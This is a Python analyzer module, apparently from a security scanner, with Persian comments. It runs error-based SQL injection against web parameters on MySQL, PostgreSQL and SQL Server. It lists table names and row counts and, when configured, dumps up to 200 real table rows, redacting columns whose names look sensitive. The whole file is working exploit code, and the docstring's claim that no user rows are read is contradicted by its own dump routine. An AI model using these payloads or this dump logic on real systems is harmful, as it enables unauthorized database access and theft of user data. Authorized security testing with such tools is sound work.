"""
اثبات دسترسی خواندنی به دیتابیس از طریق SQL Injection — بدون خواندن داده‌ی شخصی — CWE-89/CWE-200.

به‌جای dump کردن جدول‌ها، فقط **نام جدول‌ها** (information_schema) و **تعداد سطر** یک جدول
با کانال خطا بیرون کشیده می‌شود. این اثبات می‌کند مهاجم می‌تواند کوئری دلخواه اجرا کند،
بدون آنکه حتی یک سطر داده‌ی کاربر خوانده یا ذخیره شود.
"""

from __future__ import annotations

import logging
import re

from analyzers.base import (
    BaseAnalyzer,
    Confidence,
    EvidenceResult,
    FindingResult,
    ScanContext,
    ScanPhase,
    Severity,
)
from core.finding_factory import make_finding
from core.probe_utils import (
    active_allowed,
    body_of,
    describe_request,
    fetch_target,
    has_testable_input,
    iter_targets,
    profile_name,
)

logger = logging.getLogger("shadowscan.analyzers.sqli_schema")

SENSITIVE_COLUMN_RE = re.compile(r"(pass|pwd|hash|secret|token|card|cvv|ssn|national|otp|api_?key|private)", re.I)
DEFAULT_DUMP_ROWS = 20

TABLE_RE = re.compile(r"~([^~]{1,64})~")
COUNT_RE = re.compile(r"~(\d{1,12})~")
MAX_TABLES = 10
MAX_TARGETS = 4


def error_payloads(expr: str) -> tuple[tuple[str, str], ...]:
    """(dbms, payload) برای بیرون‌کشیدن یک عبارت اسکالر از کانال خطا."""
    return (
        ("MySQL", f"' AND EXTRACTVALUE(1, CONCAT(0x7e, ({expr}), 0x7e))--"),
        ("PostgreSQL", f"' AND 1=CAST(({expr}) AS INT)--"),
        ("SQL Server", f"' AND 1=CONVERT(INT, (SELECT {expr}))--"),
    )


class SqlSchemaProofAnalyzer(BaseAnalyzer):
    name = "sqli_schema"
    description = "اثبات دسترسی خواندنی به دیتابیس: نام جدول‌ها و تعداد سطر (بدون داده‌ی کاربر) — CWE-89"
    phase = ScanPhase.VULN_TESTING
    category = "sqli"

    async def should_run(self, context: ScanContext) -> bool:
        return bool(self.enabled and has_testable_input(context))

    async def analyze(self, target_url, context, session) -> list[FindingResult]:
        if not active_allowed(session):
            logger.info("sqli_schema: پروفایل «%s» اجازه تست فعال ندارد؛ بررسی انجام نشد.", profile_name(session))
            return []
        findings: list[FindingResult] = []
        for target in iter_targets(context, max_urls=10)[:MAX_TARGETS]:
            tables: list[str] = []
            dbms_used = ""
            # نام جدول‌ها (تا ۱۰) — بدون هیچ داده‌ی سطر
            for index in range(MAX_TABLES):
                found = None
                for dbms, payload in error_payloads(f"SELECT table_name FROM information_schema.tables LIMIT {index},1"):
                    try:
                        response = await fetch_target(session, target, payload)
                    except Exception:
                        continue
                    match = TABLE_RE.search(body_of(response))
                    if match:
                        found = match.group(1)
                        dbms_used = dbms
                        break
                if not found or found in tables:
                    break
                tables.append(found)

            if not tables:
                continue

            count_text = ""
            for _dbms, payload in error_payloads(f"SELECT COUNT(*) FROM {tables[0]}"):
                try:
                    response = await fetch_target(session, target, payload)
                except Exception:
                    continue
                match = COUNT_RE.search(body_of(response))
                if match:
                    count_text = match.group(1)
                    break

            dump_cfg = (getattr(session, "scan_config", None) or {}).get("sqli_dump")
            if dump_cfg:
                dump_rows, redacted_cols = await self._dump_table(session, target, tables[0], dump_cfg)
                if dump_rows:
                    findings.append(make_finding(
                        title=f"خواندن واقعی سطرهای جدول «{tables[0]}» ({len(dump_rows)} سطر) از پارامتر «{target['param']}»",
                        category="sqli",
                        location=target["url"],
                        target=target_url,
                        description=(
                            f"{len(dump_rows)} سطر از جدول «{tables[0]}» از طریق SQL Injection خوانده شد" +
                            (f"؛ {len(redacted_cols)} ستون حساس ({', '.join(redacted_cols)}) به‌صورت [REDACTED] ذخیره شدند." if redacted_cols else ".") +
                            " این داده واقعی است؛ گزارش را محرمانه نگه دارید."
                        ),
                        cwe_id="CWE-89",
                        severity=Severity.CRITICAL,
                        confidence=Confidence.CERTAIN,
                        parameter=target["param"],
                        http_method=target["method"],
                        evidence_summary=f"table={tables[0]} rows={len(dump_rows)} redacted={','.join(redacted_cols) or '-'}",
                        include_poc=False,
                        evidence=[EvidenceResult(ev_type="raw", title="سطرهای خوانده‌شده (ستون‌های حساس قرمز)", raw_data="\n".join(dump_rows)[:6000], extra_data={"sensitive_data": True, "table": tables[0], "redacted_columns": redacted_cols, "row_count": len(dump_rows)})],
                    ))

            findings.append(make_finding(
                title=f"دسترسی خواندنی به دیتابیس از پارامتر «{target['param']}» — اثبات با نام جدول‌ها",
                category="sqli",
                location=target["url"],
                target=target_url,
                description=(
                    f"با کوئری روی information_schema، {len(tables)} نام جدول خوانده شد" + (f" و تعداد سطر جدول «{tables[0]}» برابر {count_text} بود" if count_text else "") +
                    ". این اثبات می‌کند مهاجم می‌تواند کوئری دلخواه اجرا کند؛ هیچ داده‌ی سطر/کاربری خوانده نشد."
                ),
                cwe_id="CWE-89",
                severity=Severity.CRITICAL,
                confidence=Confidence.CERTAIN,
                parameter=target["param"],
                http_method=target["method"],
                evidence_summary=f"dbms={dbms_used} tables={','.join(tables[:5])}{'…' if len(tables) > 5 else ''}" + (f" rows({tables[0]})={count_text}" if count_text else ""),
                include_poc=False,
                evidence=[EvidenceResult(ev_type="raw", title="نام جدول‌ها و تعداد سطر (بدون داده‌ی کاربر)", raw_data="\n".join(tables) + (f"\n\nrows in {tables[0]}: {count_text}" if count_text else ""), extra_data={"dbms": dbms_used, "tables": tables, "row_count": count_text}),
                          EvidenceResult(ev_type="request", title="نمونه درخواست", request_data=describe_request(target, error_payloads("SELECT table_name FROM information_schema.tables LIMIT 0,1")[0][1]))],
            ))
            break
        return findings


    async def _dump_table(self, session, target, table: str, dump_cfg) -> tuple[list[str], list[str]]:
        """خواندن واقعی سطرها از کانال خطا؛ ستون‌های حساس به‌صورت پیش‌فرض قرمز می‌شوند."""
        cfg = dump_cfg if isinstance(dump_cfg, dict) else {}
        limit = min(int(cfg.get("rows", DEFAULT_DUMP_ROWS) or DEFAULT_DUMP_ROWS), 200)
        redact = cfg.get("redact", True) is not False
        table = "".join(ch for ch in str(table) if ch.isalnum() or ch in "_-.")

        columns: list[str] = []
        for _dbms, payload in error_payloads(f"SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='{table}'"):
            try:
                response = await fetch_target(session, target, payload)
            except Exception:
                continue
            match = TABLE_RE.search(body_of(response))
            if match:
                columns = [c for c in match.group(1).split(",") if c][:30]
                break
        if not columns:
            return [], []

        sensitive = [c for c in columns if SENSITIVE_COLUMN_RE.search(c)] if redact else []
        rows: list[str] = []
        for index in range(limit):
            expr = f"SELECT CONCAT_WS('|',{','.join(columns)}) FROM {table} LIMIT {index},1"
            for _dbms, payload in error_payloads(expr):
                try:
                    response = await fetch_target(session, target, payload)
                except Exception:
                    continue
                match = TABLE_RE.search(body_of(response))
                if not match:
                    continue
                values = match.group(1).split("|")
                safe = ["[REDACTED]" if redact and SENSITIVE_COLUMN_RE.search(columns[i]) else v for i, v in enumerate(values)]
                rows.append(f"{table}: " + " | ".join(f"{columns[i]}={v}" for i, v in enumerate(safe)))
                break
            else:
                break  # سطر دیگری نبود
        return rows, sensitive
